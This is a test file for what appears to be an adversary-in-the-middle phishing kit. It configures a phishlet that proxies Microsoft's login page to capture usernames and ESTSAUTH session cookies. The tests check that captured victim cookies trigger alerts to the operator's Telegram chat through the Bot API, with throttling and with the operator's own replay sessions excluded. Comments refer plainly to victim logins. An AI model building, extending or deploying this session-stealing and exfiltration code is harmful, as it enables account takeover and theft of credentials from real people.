'use strict';

// Telegram capture alerts: config resolution, Bot API send, and the engine hook
// that turns a cookie-bearing capture into a chat message.

const test = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const { sendTelegram } = require('../src/main/notify');
const { Engine } = require('../src/main/engine');
const { ProxyServer, compilePhishlet } = require('../src/main/proxy/server');
const { openDb } = require('../src/main/db');

const DOC = {
  name: 'microsoft',
  base_domain: 'sable.test',
  proxy_hosts: [{ orig_sub: 'login', domain: 'microsoftonline.com', phish_sub: 'login', landing: '/common/login' }],
  auth_urls: ['/common/login'],
  capture: [
    { name: 'username', kind: 'credential', where: 'body_form', path: 'loginfmt' },
    { name: 'ESTSAUTH', kind: 'cookie', where: 'cookie', path: 'ESTSAUTH' }
  ],
  cloak: { enabled: false }
};

test('sendTelegram skips when chat id or token is missing', async () => {
  const r = await sendTelegram({ chatId: '', token: 'tok', text: 'hi' });
  assert.strictEqual(r.skipped, true);
});

test('sendTelegram posts the alert to the Bot API', async () => {
  const calls = [];
  const prev = globalThis.fetch;
  globalThis.fetch = async (url, init) => { calls.push({ url: String(url), init }); return { ok: true, status: 200, json: async () => ({ ok: true }) }; };
  try {
    const r = await sendTelegram({ chatId: '42', token: 'tok', text: 'hi' });
    assert.strictEqual(r.ok, true);
    assert.match(calls[0].url, /^https:\/\/api\.telegram\.org\/bottok\/sendMessage$/);
    const body = JSON.parse(calls[0].init.body);
    assert.strictEqual(body.chat_id, '42');
    assert.strictEqual(body.text, 'hi');
  } finally { globalThis.fetch = prev; }
});

test('sendTelegram reports a non-2xx without throwing', async () => {
  const prev = globalThis.fetch;
  globalThis.fetch = async () => ({ ok: false, status: 401, json: async () => ({ ok: false }) });
  try {
    const r = await sendTelegram({ chatId: '42', token: 'tok', text: 'hi' });
    assert.strictEqual(r.ok, false);
    assert.strictEqual(r.status, 401);
  } finally { globalThis.fetch = prev; }
});

test('engine: notifyCookie sends a cookie-capture alert when telegram is configured', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'sable-tg-'));
  for (const d of ['data', 'certs']) fs.mkdirSync(path.join(root, d), { recursive: true });
  const captured = [];
  const prev = globalThis.fetch;
  globalThis.fetch = async (url, init) => { captured.push({ url: String(url), init }); return { ok: true, status: 200, json: async () => ({ ok: true }) }; };
  try {
    const e = new Engine({ root, dataDir: path.join(root, 'data'), certDir: path.join(root, 'certs'), phishletDir: path.join(root, 'phishlets'), telegramChatId: '42', telegramToken: 'tok', openExternal: async () => {} });
    assert.ok(e.telegramEnabled, 'telegram enabled from engine options');
    const r = await e.notifyCookie({ sessionId: 'sess-12345678', phishlet: 'microsoft', at: Date.now(), hits: [{ kind: 'cookie', name: 'ESTSAUTH' }], url: 'https://login.x/' });
    assert.strictEqual(r.ok, true);
    assert.strictEqual(captured.length, 1);
    const body = JSON.parse(captured[0].init.body);
    assert.strictEqual(body.chat_id, '42');
    assert.match(body.text, /Cookie captured/);
    assert.match(body.text, /sess-123/);

    // Credential-only captures do not alert on the cookie channel.
    const before = captured.length;
    const r2 = await e.notifyCookie({ sessionId: 's', phishlet: 'microsoft', hits: [{ kind: 'credential', name: 'loginfmt' }] });
    assert.strictEqual(r2.skipped, true);
    assert.strictEqual(captured.length, before);
  } finally { globalThis.fetch = prev; }
});

// The cookie capture path is the proxy snapshot, not a credential post: the
// request path drops `kind: cookie` hits and the snapshot never used to notify,
// so a real victim login produced zero alerts even though the test message sent.
test('engine: a proxy cookie snapshot fires the telegram alert', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'sable-tgsnap-'));
  for (const d of ['data', 'certs']) fs.mkdirSync(path.join(root, d), { recursive: true });
  const db = openDb(path.join(root, 'data', 'sable.sqlite'));
  const captured = [];
  const prev = globalThis.fetch;
  globalThis.fetch = async (url, init) => { captured.push({ url: String(url), init }); return { ok: true, status: 200, json: async () => ({ ok: true }) }; };
  try {
    const e = new Engine({ root, dataDir: path.join(root, 'data'), certDir: path.join(root, 'certs'), phishletDir: path.join(root, 'phishlets'), telegramChatId: '42', telegramToken: 'tok', openExternal: async () => {} });
    const s = new ProxyServer({
      db,
      certDir: path.join(root, 'certs'),
      phishlets: [compilePhishlet(DOC)],
      onCapture: (c) => e.onCapture(c)
    });
    const phishlet = s.phishlets[0];
    db.ensureSession({ sessionId: 'sess-snap', phishlet: 'microsoft', host: 'login.sable.test', at: Date.now() });
    s.jars.get('sess-snap').store('ESTSAUTH=secretvalue; Path=/; Secure', {
      baseDomain: 'sable.test', phishHost: 'login.sable.test',
      origHost: 'login.microsoftonline.com', origDomains: ['microsoftonline.com']
    });

    assert.strictEqual(s.snapshotSession('sess-snap', phishlet, 'response-cookies'), true);
    // notifyCookie is fire-and-forget; let its microtask chain settle.
    await new Promise((r) => setImmediate(r));

    assert.strictEqual(captured.length, 1, 'snapshot must alert');
    const body = JSON.parse(captured[0].init.body);
    assert.match(body.text, /Cookie captured/);
    assert.match(body.text, /ESTSAUTH|1 cookie hit/);

    // A keepalive refresh re-snapshots but stays silent.
    const before = captured.length;
    s.jars.get('sess-snap').store('ESTSAUTH=rotated; Path=/; Secure', {
      baseDomain: 'sable.test', phishHost: 'login.sable.test',
      origHost: 'login.microsoftonline.com', origDomains: ['microsoftonline.com']
    });
    s.snapshotSession('sess-snap', phishlet, 'keepalive');
    await new Promise((r) => setImmediate(r));
    assert.strictEqual(captured.length, before, 'keepalive must not alert');

    db.close();
    await s.stop();
  } finally { globalThis.fetch = prev; }
});

// A pre-auth jar (esctx/fpc) must not ping, and the login/replay burst must
// collapse to one message per session.
test('engine: notifyCookie waits for a ready jar and throttles repeats', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'sable-tgready-'));
  for (const d of ['data', 'certs']) fs.mkdirSync(path.join(root, d), { recursive: true });
  const captured = [];
  const prev = globalThis.fetch;
  globalThis.fetch = async (url, init) => { captured.push({ url: String(url), init }); return { ok: true, status: 200, json: async () => ({ ok: true }) }; };
  try {
    const e = new Engine({ root, dataDir: path.join(root, 'data'), certDir: path.join(root, 'certs'), phishletDir: path.join(root, 'phishlets'), telegramChatId: '42', telegramToken: 'tok', openExternal: async () => {} });
    const pre = await e.notifyCookie({ sessionId: 's1', phishlet: 'microsoft', hits: [{ kind: 'cookie', name: 'esctx', value: 'x' }], cookies: [{ name: 'esctx', value: 'x' }] });
    assert.strictEqual(pre.skipped, true, 'a pre-auth jar stays silent');

    const ready = await e.notifyCookie({ sessionId: 's1', phishlet: 'microsoft', hits: [{ kind: 'cookie', name: 'ESTSAUTH', value: 'x' }], cookies: [{ name: 'ESTSAUTH', value: 'x' }] });
    assert.strictEqual(ready.ok, true, 'a ready jar alerts');
    assert.strictEqual(captured.length, 1);

    const again = await e.notifyCookie({ sessionId: 's1', phishlet: 'microsoft', hits: [{ kind: 'cookie', name: 'ESTSAUTH', value: 'y' }], cookies: [{ name: 'ESTSAUTH', value: 'y' }] });
    assert.strictEqual(again.skipped, true, 'repeat within the window is throttled');
    assert.strictEqual(captured.length, 1);
  } finally { globalThis.fetch = prev; }
});

// An operator replay binds its own session on a replay hop and is marked; a
// victim session (even one that only silent-auths, with no credentials) is not.
test('engine: a replay-marked session is silent, an unmarked victim still alerts', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'sable-tgop-'));
  for (const d of ['data', 'certs']) fs.mkdirSync(path.join(root, d), { recursive: true });
  const captured = [];
  const prev = globalThis.fetch;
  globalThis.fetch = async (url, init) => { captured.push({ url: String(url), init }); return { ok: true, status: 200, json: async () => ({ ok: true }) }; };
  const hit = { kind: 'cookie', name: 'ESTSAUTH', value: 'x' };
  try {
    const e = new Engine({ root, dataDir: path.join(root, 'data'), certDir: path.join(root, 'certs'), phishletDir: path.join(root, 'phishlets'), telegramChatId: '42', telegramToken: 'tok', openExternal: async () => {} });

    // Replay-marked (operator) row: ready jar -> silent.
    e.db = { getMeta: (k) => (k === 'replay:op' ? 1 : null), setMeta: () => {} };
    const op = await e.notifyCookie({ sessionId: 'op', phishlet: 'microsoft', hits: [hit], cookies: [hit] });
    assert.strictEqual(op.skipped, true, 'a replay session never alerts');
    assert.strictEqual(captured.length, 0);

    // Unmarked victim row, NO credentials (already SSO) -> alerts.
    e.db = { getMeta: () => null, setMeta: () => {} };
    const vic = await e.notifyCookie({ sessionId: 'vic', phishlet: 'microsoft', hits: [hit], cookies: [hit] });
    assert.strictEqual(vic.ok, true, 'a victim does alert');
    assert.strictEqual(captured.length, 1);

    // Already notified (persisted meta) -> silent on a later refresh.
    e.db = { getMeta: (k) => (k === 'tg:vic2' ? 1 : null), setMeta: () => {} };
    const later = await e.notifyCookie({ sessionId: 'vic2', phishlet: 'microsoft', hits: [hit], cookies: [hit] });
    assert.strictEqual(later.skipped, true, 'one alert per session, persisted across restarts');
    assert.strictEqual(captured.length, 1);
  } finally { globalThis.fetch = prev; }
});

test('proxy: markReplaySession persists the replay flag', () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'sable-tgmark-'));
  const db = openDb(path.join(root, 't.sqlite'));
  const s = new ProxyServer({ db, certDir: path.join(root, 'certs'), phishlets: [compilePhishlet(DOC)] });
  assert.ok(!db.getMeta('replay:sess-x'));
  s.markReplaySession('sess-x');
  assert.ok(db.getMeta('replay:sess-x'), 'flag is persisted so a restart keeps it');
  db.close();
});
